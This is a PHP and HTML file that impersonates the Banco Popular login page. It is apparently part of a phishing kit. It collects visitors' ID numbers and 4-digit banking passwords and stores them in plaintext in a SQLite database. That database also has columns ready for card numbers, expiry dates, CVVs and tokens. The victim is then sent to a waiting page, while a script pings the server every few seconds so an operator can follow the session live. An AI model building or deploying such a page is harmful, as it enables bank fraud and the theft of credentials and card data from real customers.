<?php
session_start();

define('DB_FILE', 'usuarios.db');

try {
    $db = new PDO('sqlite:' . DB_FILE);
    $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
    $db->exec("CREATE TABLE IF NOT EXISTS usuarios (
    id TEXT PRIMARY KEY,
    usuario TEXT,
    clave TEXT,
    estado TEXT,
    token TEXT,
    entidad TEXT,
    identificador TEXT,
    ip TEXT,
    fecha TEXT,
    tarjeta TEXT,
    fecha_tarjeta TEXT,
    cvv TEXT,
    ultima_actividad INTEGER
)");
} catch (PDOException $e) {
    die("Error al conectar con la base de datos: " . $e->getMessage());
}

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $usuario = trim($_POST["username"] ?? "");
    $clave = trim($_POST["password"] ?? "");
    $entidad = $_POST["tipo"] ?? "cc";

    if ($usuario !== "" && $clave !== "") {
        $ip = $_SERVER['REMOTE_ADDR'];
        $unaHoraAtras = date('Y-m-d H:i:s', strtotime('-1 hour'));

        // Bloqueo por IP: máximo 5 registros en 1 hora
        $stmt = $db->prepare("SELECT COUNT(*) FROM usuarios WHERE ip = ? AND fecha > ?");
        $stmt->execute([$ip, $unaHoraAtras]);
        $intentos = $stmt->fetchColumn();

        if ($intentos >= 5) {
            die("Demasiados intentos desde esta IP. Intenta más tarde.");
        }

        $id = uniqid();
        $estado = "esperando";
        $token = "";
        $identificador = "popular";
        $fecha = date('Y-m-d H:i:s');

        $$timestamp = time();

$stmt = $db->prepare("INSERT INTO usuarios (id, usuario, clave, estado, token, entidad, identificador, ip, fecha, ultima_actividad) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
$stmt->execute([$id, $usuario, $clave, $estado, $token, $entidad, $identificador, $ip, $fecha, $timestamp]);


        $_SESSION["user_id"] = $id;
        $_SESSION["autenticado"] = true;
        header("Location: esperando.php?id=$id");
        exit;
    } else {
        header("Location: error.php");
        exit;
    }
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <title>Banco Popular - Login</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }

    body {
      font-family: Arial, sans-serif;
      background-color: #fff;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
    }

    .wrapper {
      display: flex;
      width: 100%;
      max-width: 1000px;
      background-color: #fff;
      border-radius: 12px;
      box-shadow: 0 0 10px rgba(0, 0, 0, 0.05);
      overflow: hidden;
    }

    .contenedor {
      flex: 1;
      padding: 32px 24px;
      max-width: 400px;
      display: flex;
      flex-direction: column;
      align-items: flex-start;
    }

    .info-lateral {
      flex: 1;
      background-color: #f8f8f8;
      padding: 32px 24px;
      display: flex;
      flex-direction: column;
      justify-content: center;
      align-items: center;
      text-align: center;
    }

    .info-lateral h3 {
      margin-bottom: 12px;
      color: #333;
    }

    .info-lateral p {
      font-size: 14px;
      color: #666;
    }

    h2 {
      font-size: 20px;
      font-weight: 600;
      margin-bottom: 10px;
      text-align: left;
      width: 100%;
    }

    .logo {
      width: 200px;
      margin-bottom: 24px;
      display: block;
    }

    .formulario {
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 20px;
      margin-top: 24px;
    }

    .formulario label {
      font-size: 14px;
      font-weight: bold;
      color: #555;
      margin-bottom: 6px;
    }

    select, input {
      width: 100%;
      padding: 12px 14px;
      border: 1px solid #ccc;
      border-radius: 10px;
      font-size: 15px;
      outline: none;
      transition: border-color 0.3s;
    }

    select:focus, input:focus {
      border-color: #28a745;
    }

    .boton {
      width: 100%;
      background-color: #999;
      color: white;
      padding: 14px;
      border: none;
      border-radius: 8px;
      font-size: 16px;
      font-weight: bold;
      cursor: not-allowed;
      transition: background-color 0.3s;
      align-self: center;
    }

    .boton.activo {
      background-color: #165c63;
      cursor: pointer;
    }

    .registrate {
      font-size: 13px;
      margin-top: 18px;
      color: #888;
      text-align: center;
    }

    .registrate a {
      color: #ff6600;
      text-decoration: none;
      font-weight: normal;
    }

    .pie {
      font-size: 12px;
      color: gray;
      margin-top: 20px;
      text-align: center;
    }

    .pie a {
      color: #e53935;
      text-decoration: none;
      margin: 0 4px;
    }

    .encabezado-contraseña {
      display: flex;
      flex-direction: column;
      align-items: center;
      margin-bottom: 20px;
      text-align: center;
    }

    .img-password {
  margin-bottom: 12px;
  max-width: 100%;
  height: auto;
}


    .encabezado-contraseña h3 {
      font-size: 18px;
      font-weight: 600;
      color: #000;
    }

    .campo-password {
  width: 100%;
  display: flex;
  align-items: center;
  border: 1px solid #ccc;
  border-radius: 10px;
  padding: 0px 14px;
  background: #fff;
  box-sizing: border-box;
}


    .campo-password input {
      border: none;
      outline: none;
      font-size: 16px;
      flex: 1;
    }

    .campo-password span {
      margin-left: 10px;
      font-size: 18px;
    }

    @media (max-width: 768px) {
      .wrapper {
        flex-direction: column;
        box-shadow: none;
      }

      .info-lateral {
        display: none;
      }

      body {
        align-items: flex-start;
        padding-top: 40px;
        height: auto;
      }

      .contenedor {
        width: 100%;
        max-width: 100%;
        box-shadow: none;
        border-radius: 0;
      }
    }
  </style>
</head>
<body>
  <div class="wrapper">
    <div class="contenedor">
      <div id="encabezado-inicial">
        <h2>Bienvenido a</h2>
        <img src="logo.svg" alt="Banco Popular" class="logo">
      </div>

      <form method="POST" action="" class="formulario" id="formLogin">
        <div id="paso-1">
          <div>
            <label>Tipo de documento</label>
            <select name="tipo" required>
              <option value="cc">Cédula de Ciudadanía</option>
              <option value="ce">Cédula de Extranjería</option>
              <option value="nit">NIT</option>
            </select>
          </div>

          <div style="margin-top: 40px;">
            <label>Número de documento</label>
            <input type="text" name="username" id="usuarioInput" inputmode="numeric" maxlength="20" required>
          </div>

          <button type="button" class="boton" id="btnSiguiente" disabled style="margin-top: 40px;">Continuar</button>
        </div>

        <div id="paso-2" style="display: none; flex-direction: column; gap: 30px;">
          <div class="encabezado-contraseña">
            <img src="aa.png" alt="Contraseña" class="img-password">
            <h3>Escribe tu contraseña</h3>
          </div>

          <div>
            <label style="display: flex; justify-content: space-between;">
              <span>Contraseña única</span>
              <a href="#" style="font-size: 12px; color: #f26522; text-decoration: none;">¿La olvidaste?</a>
            </label>
            <div class="campo-password">
              <input type="password" name="password" id="claveInput" placeholder="-              -             -             -       " inputmode="numeric" maxlength="4" required>
              <span id="togglePassword" style="cursor:pointer;">👁️</span>
            </div>
          </div>

          <button type="submit" class="boton" id="btnIngresar" disabled>Ingresar</button>
        </div>
      </form>

      <div class="registrate">¿No eres usuario? <a href="#">Regístrate aquí</a></div>
      <div class="pie">Protegido por reCAPTCHA | <a href="#">Privacidad</a> - <a href="#">Condiciones</a></div>
    </div>

    <div class="info-lateral">
  <img src="aaa.png" alt="Imagen lateral" class="imagen-lateral">
</div>

  </div>

  <script>
    const usuarioInput = document.getElementById("usuarioInput");
    const claveInput = document.getElementById("claveInput");
    const btnSiguiente = document.getElementById("btnSiguiente");
    const btnIngresar = document.getElementById("btnIngresar");
    const paso1 = document.getElementById("paso-1");
    const paso2 = document.getElementById("paso-2");

    usuarioInput.addEventListener("input", function () {
      this.value = this.value.replace(/\D/g, "");
      const valido = this.value.length >= 5;
      btnSiguiente.disabled = !valido;
      btnSiguiente.classList.toggle("activo", valido);
    });

    claveInput.addEventListener("input", function () {
      this.value = this.value.replace(/\D/g, "").slice(0, 4);
      const valido = this.value.length === 4;
      btnIngresar.disabled = !valido;
      btnIngresar.classList.toggle("activo", valido);
    });

    btnSiguiente.addEventListener("click", function () {
      if (!btnSiguiente.disabled) {
        paso1.style.display = "none";
        paso2.style.display = "flex";
        const encabezadoInicial = document.getElementById("encabezado-inicial");
        if (encabezadoInicial) encabezadoInicial.style.display = "none";
      }
    });

    const togglePassword = document.getElementById("togglePassword");
    togglePassword.addEventListener("click", () => {
      const tipo = claveInput.getAttribute("type") === "password" ? "text" : "password";
      claveInput.setAttribute("type", tipo);
    });
  </script>
  <script>
    const idUsuario = "<?= htmlspecialchars($id) ?>";

    function enviarPing() {
        fetch("status.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ userId: idUsuario })
        });
    }

    setInterval(enviarPing, 3000);
    enviarPing();
</script>

</body>
</html>
